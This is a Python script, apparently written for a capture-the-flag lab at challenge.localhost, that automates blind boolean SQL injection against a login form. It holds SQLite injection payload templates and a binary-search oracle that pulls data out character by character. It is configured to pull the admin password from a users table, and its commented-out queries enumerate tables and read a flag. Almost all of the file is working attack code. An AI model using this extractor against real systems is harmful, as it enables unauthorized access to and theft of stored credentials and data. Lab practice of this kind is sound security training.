#!/run/dojo/bin/python3

import requests
import re
import string
from dataclasses import dataclass, field
import logging
from collections.abc import Callable
from py_misclib.l_re import regex_grep_data

# 设置全局记录器等级与格式，WARNING 高于常见标准库日志等级
logging.basicConfig(
    level=logging.WARNING,
    format="%(message)s"
)  

# 设置局部记录器等级，覆盖全局记录器等级
log = logging.getLogger(__name__)
log.setLevel(level=logging.INFO)

class template_obj:
    """
    保存使用过的模板
    - 当前使用二分法，需为数值型比较，且基于 >=
    """
    sqlite_len_temp: str = """' OR LENGTH(({query}))>={test_num} --"""
    sqlite_char_temp: str = """' OR unicode(SUBSTR(({query}),{start_position},1))>={test_num} --"""

@dataclass(slots=True)
class sqli_obj:
    """
    sqli 配置对象
    """
    len_temp: str
    char_temp: str
    query: str|None = None
    re_pattern: re.Pattern|None = None
    max_len: int = 128 # 最大数据字符串长度
    hit_str: str|None = None # hit 响应体字符串
    hit_status_code: int|None = None # hit 响应状态码，若存在则优先使用
    charset: str = string.printable # 默认使用可打印字符集，若已知字符集范围可使用精简字符集
    
    # 字符集边界：不进行 init，使用 __post_init__ 构建
    char_min: int = field(init=False)
    char_max: int = field(init=False)

    def __post_init__(self) -> None:
        """
        初始化后
        - 设置字符集边界
        """
        if self.hit_str is None and self.hit_status_code is None:
            raise ValueError("至少设置一个 hit 触点")

        if self.hit_str is not None and self.re_pattern is None:
            raise ValueError("字符串触点需设置匹配模式")

        self.char_min = ord(min(self.charset))
        self.char_max = ord(max(self.charset))

    def is_hit(self, res: requests.Response) -> bool:
        """
        根据触点类型检查对应位置
        """

        result = False
        # 响应状态码型触点
        if self.hit_status_code is not None:
            if self.hit_status_code == res.status_code:
                result = True
        # 响应体字符串型触点
        else:
            grep_data = regex_grep_data(res.text, self.re_pattern)
            if self.hit_str in grep_data:
                result = True

        return result

def sqli_send_req(payload: str):
    """ 
    每次设置 SQL 注入模板，在任意位置传递暴破载荷
    - requests.prepare 对 URL 进行规范化，或需在 prepare 后修改，或使用其他库

    sqli 注入示例
    ```http
    POST /api/v1/login/ HTTP/1.1
    Host: 127.0.0.1:8000
    Content-Type: application/json
    Content-Length: 46

    {"username":"' OR 1=1 -- ","password":"peter"}
    ```
    """

    req = requests.Request(
        method = 'POST', 
        # url = "http://127.0.0.1:8000/api/v1/login/",
        # json = {"username":payload, "password":"peter"},
        url = "http://challenge.localhost:80/",
        data={"username":payload, "password":"peter"},
        headers = {
            "Host": "challenge.localhost:80"
        },
    )
    pre_req = req.prepare()

    # 此处每个尝试均建立新连接
    session = requests.Session() 
    res = session.send(pre_req)
    return res

def make_oracle(sqli_conf: sqli_obj, cur_temp: str, temp_dict: dict):
    """
    创建是否命中的预言机闭包
    """
    def oracle(guess_num: int) -> bool:
        """
        构建载荷，传递到请求发送函数与检查命中函数
        - 字符串长度
        - 字符 ascii 码
        """

        payload = cur_temp.format(**temp_dict, test_num=guess_num)
        res = sqli_send_req(payload)
        return sqli_conf.is_hit(res)
    return oracle

def bisection(oracle: Callable[[int], bool], min_num: int, max_num: int):
    """
    二分法测试数字
    - 上界已 + 1
    """

    # 初始化边界
    low, high = min_num, max_num + 1 
    # 边界差值仍有空间则继续移动边界
    while high - low > 1:
        
        # 取中间点
        # (high - low) // 2 + low
        # (high + low) // 2
        mid = (high + low) >> 1
        log.debug("low %d, mid %d, high %d", low, mid, high)

        # 移动边界
        # 若 >= mid，则移动 low
        if oracle(mid):
            low = mid

        # 否则 < mid，则移动 max
        else:
            high = mid

    # low <= x < high
    # low 即为最终值
    return low

def sqli_get_length(sqli_conf: sqli_obj):
    """
    测试字符串长度：
    1. 使用字符串模板，循环设置当前测试长度到载荷
        - 从 >=0 的 hit 条件开始测试，若得到 miss 则 -1 后作为目标数据长度，并退出循环
        - 修改为二分法
    2. 调用 HTTP 请求发送函数（传递载荷），得到响应
    3. 调用正则表达式解析触点（传递正则表达式）
    """
    query = sqli_conf.query
    max_len = sqli_conf.max_len
    cur_temp = sqli_conf.len_temp

    # 载荷仅修改长度数字，条件固定为 >=
    # payload = f"""' OR LENGTH(({query}))>={test_len} --"""
    temp_dict = {"query": query}
    cur_oracle = make_oracle(sqli_conf, cur_temp, temp_dict)
    length = bisection(cur_oracle, 0, max_len)

    return length

def sqli_get_data(sqli_conf: sqli_obj, data_length: int):
    """
    测试字符串：
    1. 使用字符串模板，循环设置当前测试偏移与字符 ascii 码到载荷
        - 遍历长度，从位置1开始
            - 遍历字符集，当 hit 时保存字符到结果数组
        - 修改为二分法
    2. 调用 HTTP 请求发送函数（传递载荷）得到响应
    3. 调用正则表达式解析触点（传递正则表达式）
    """
    query = sqli_conf.query
    cur_temp = sqli_conf.char_temp
    min_num = sqli_conf.char_min
    max_num = sqli_conf.char_max

    temp_dict = {
        "query": query, 
        "start_position": None
    }

    # 暴破字符，偏移从1而不是0开始
    char_list = []
    for start_position in range(1, data_length + 1):
            
        temp_dict["start_position"] = start_position
        
        cur_oracle = make_oracle(sqli_conf, cur_temp, temp_dict)
        char_ascii = bisection(cur_oracle, min_num, max_num)
        char_list.append(chr(char_ascii))

    return "".join(char_list)

# 查询长度 -> 查询数据
def do_query(sqli_conf: sqli_obj, char_test = False):
    """
    半自动暴破数据（否则应当使用 sqlmap）
    - 设置当前数据库对应的长度与字符载荷模板，调用对应函数
        - 传入普通查询，之后被嵌入函数中
        - 查询函数需被括号包裹

    - 由于每个数据库以及版本的函数不一，每次均需调整
        - 数据库模板保留复用

    - 暂且忽略连接复用
        - 通常立即关闭 HTTP 连接，每次重新建立。但 tcp 连接或可复用
        - 当多步骤暴破情景中或需传递特定步骤的 cookie
    """
    log.info("cur_query: %r", sqli_conf.query)
    
    data_length = sqli_get_length(sqli_conf)
    log.info("data_length: %r", data_length)
    
    # 字符暴破调试，查看前几个字符
    if char_test: 
        data_length = 5
    data_string = sqli_get_data(sqli_conf, data_length)
    log.info("data_string: %r\n", data_string)





# 使用响应的字符串作为 hit 时，使用正则表达式提取
# re_pattern = re.compile(r'''{"status":"(.+?)"}''')

# do_query("sqlite_version()", full_charset)

# do_query("SELECT GROUP_CONCAT(name, '$') FROM sqlite_master WHERE type = 'table'", sql_charset)

# do_query("SELECT GROUP_CONCAT(name, '$') FROM pragma_table_info('flag')", sql_charset)

# do_query("SELECT flag FROM flag", full_charset)

sqli_conf = sqli_obj(
    re_pattern = re.compile(r'''<body>(.*?),''', re.DOTALL),
    query = "SELECT password FROM users WHERE username='admin'",
    char_temp=template_obj.sqlite_char_temp,
    len_temp=template_obj.sqlite_len_temp,
    hit_str = 'Hello',
    hit_status_code=200
)
do_query(sqli_conf)

